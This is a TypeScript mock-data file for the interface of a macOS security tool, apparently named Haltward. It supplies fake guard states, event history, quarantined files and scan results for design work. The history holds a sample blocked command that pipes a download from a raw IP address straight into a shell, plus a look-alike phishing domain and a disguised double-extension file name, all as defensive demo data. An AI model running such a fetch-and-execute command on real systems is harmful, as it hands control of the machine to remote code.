/** Pretend data for working on the look in a browser. Never part of a real build. */
import type { Bridge, Choices, Guard, Happening, Held, Status } from "./bridge";

const wait = (ms: number) => new Promise((done) => setTimeout(done, ms));
const ago = (minutes: number) => Math.floor(Date.now() / 1000) - minutes * 60;

export function demoBridge(scene: string): Bridge {
  let present = scene !== "absent";
  let halt = false;
  let terminal = false;
  const guards: Guard[] = [
    { name: "Commands", state: "on", detail: "Watching commands as they start." },
    { name: "Files", state: "on", detail: "Checking new files in Downloads, Desktop and shared folders." },
    { name: "Links", state: "on", detail: "Checking the websites every app opens." },
    { name: "Threat list", state: "on", detail: "375214 websites and 4120 malware fingerprints, made today." },
    { name: "Updates", state: "on", detail: "This is version 0.1.0. Newer ones are installed by themselves." },
  ];
  if (scene === "attention")
    Object.assign(guards[1]!, {
      state: "needs_permission",
      detail:
        "macOS does not let Haltward look in Downloads. Open System Settings > Privacy & Security > Files & Folders, allow them for Haltward, and wait a minute.",
    });
  if (scene === "off") Object.assign(guards[2]!, { state: "off", detail: "It is turned off." });
  const quietly = scene === "empty";
  const history: Happening[] = quietly
    ? []
    : [
        { time: ago(18), outcome: "stopped", title: "We stopped a dangerous command", body: "It downloads something hidden and runs it straight away. We closed it right away. If you pasted it from a website, close that page.", subject: "curl -s http://203.0.113.5/x | sh", rules: ["raw-address-run"] },
        { time: ago(140), outcome: "stopped", title: "We blocked a dangerous website", body: "login-paypa1.example is on a list of websites that steal passwords or money. We did not let it open.", subject: "login-paypa1.example", rules: ["bad-website"] },
        { time: ago(1500), outcome: "noticed", title: "Check a file before opening it", body: "It looks like a program disguised as a document. We left it where it is. Open it only if you trust where it came from.", subject: "/Users/sam/Downloads/<b>Invoice</b>_2026_final_final_really_final_version_with_a_very_long_name_that_never_ends.pdf.app", rules: ["double-ending"] },
        { time: ago(4400), outcome: "quarantined", title: "We locked away a dangerous file", body: "It is an exact copy of known malware. We moved it to quarantine, so it cannot run. You do not need to do anything.", subject: "/Users/sam/Downloads/installer.dmg", rules: ["known-malware"] },
        { time: ago(9000), outcome: "failed", title: "A dangerous file needs your help", body: "It is an exact copy of known malware. We could not move it because the disk is read-only. Do not open it. Delete it yourself.", subject: "/Volumes/USB/setup.pkg", rules: ["known-malware"] },
      ];
  let held: Held[] = quietly
    ? []
    : [
        { id: "1", time: ago(4400), original: "/Users/sam/Downloads/installer.dmg", summary: "It is an exact copy of known malware." },
        { id: "2", time: ago(20000), original: "/Users/sam/Desktop/crack/keygen.command", summary: "It steals saved passwords from browsers." },
      ];
  let choices: Choices = { look: (new URLSearchParams(location.search).get("look") as Choices["look"]) ?? "system", menu_bar: true, welcomed: present };
  const answer = async <T,>(value: () => T): Promise<T> => {
    await wait(scene === "loading" ? 1e9 : 350);
    if (!present) throw { kind: "absent", message: "the Haltward service is not running" };
    return value();
  };
  return {
    status: () => answer<Status>(() => ({ version: "0.1.0", since: ago(3000), guards: structuredClone(guards), found: quietly ? { commands: 0, websites: 0, files: 0, to_check: 0 } : { commands: 1, websites: 1, files: 1, to_check: 2 } })),
    history: () => answer(() => history),
    quarantine: () => answer(() => held),
    remove: async (id) => {
      await wait(300);
      held = held.filter((file) => file.id !== id);
      return "Deleted.";
    },
    updateThreats: async () => (await wait(1800), "You already have the newest threat list."),
    update: async () => (await wait(1800), "You already have the newest version."),
    admin: async (action) => {
      await wait(900);
      if (scene === "cancel") throw { kind: "cancelled", message: "Nothing was changed." };
      if (action.do === "install") present = true;
      if (action.do === "restore") held = held.filter((file) => file.id !== action.id);
      if (action.do === "switch") {
        const at = guards.findIndex((guard) => guard.name.toLowerCase() === action.guard);
        Object.assign(guards[at]!, action.on ? { state: "on", detail: "Watching again." } : { state: "off", detail: "It is turned off." });
      }
      return "Done.";
    },
    scan: async (_place, tell) => {
      halt = false;
      let checked = 0;
      for (; checked < 420 && !halt; checked += 14) {
        tell({ checked, total: 420 });
        await wait(80);
      }
      const findings = quietly ? [] : [{ path: "/Users/sam/Downloads/tool.command", verdict: "dangerous" as const, summary: "It steals saved passwords from browsers." }];
      return { checked, skipped: 3, finished: !halt, findings };
    },
    stopScan: async () => void (halt = true),
    choices: async () => choices,
    saveChoices: async (next) => void (choices = next),
    terminal: async () => terminal,
    setTerminal: async (on) => {
      await wait(300);
      terminal = on;
      return on ? "New terminal windows check commands before they run." : "New terminal windows no longer check commands before they run.";
    },
    openPrivacySettings: async () => {},
    openUninstaller: async () => {},
    onHappening: () => () => {},
    onGo: () => () => {},
  };
}
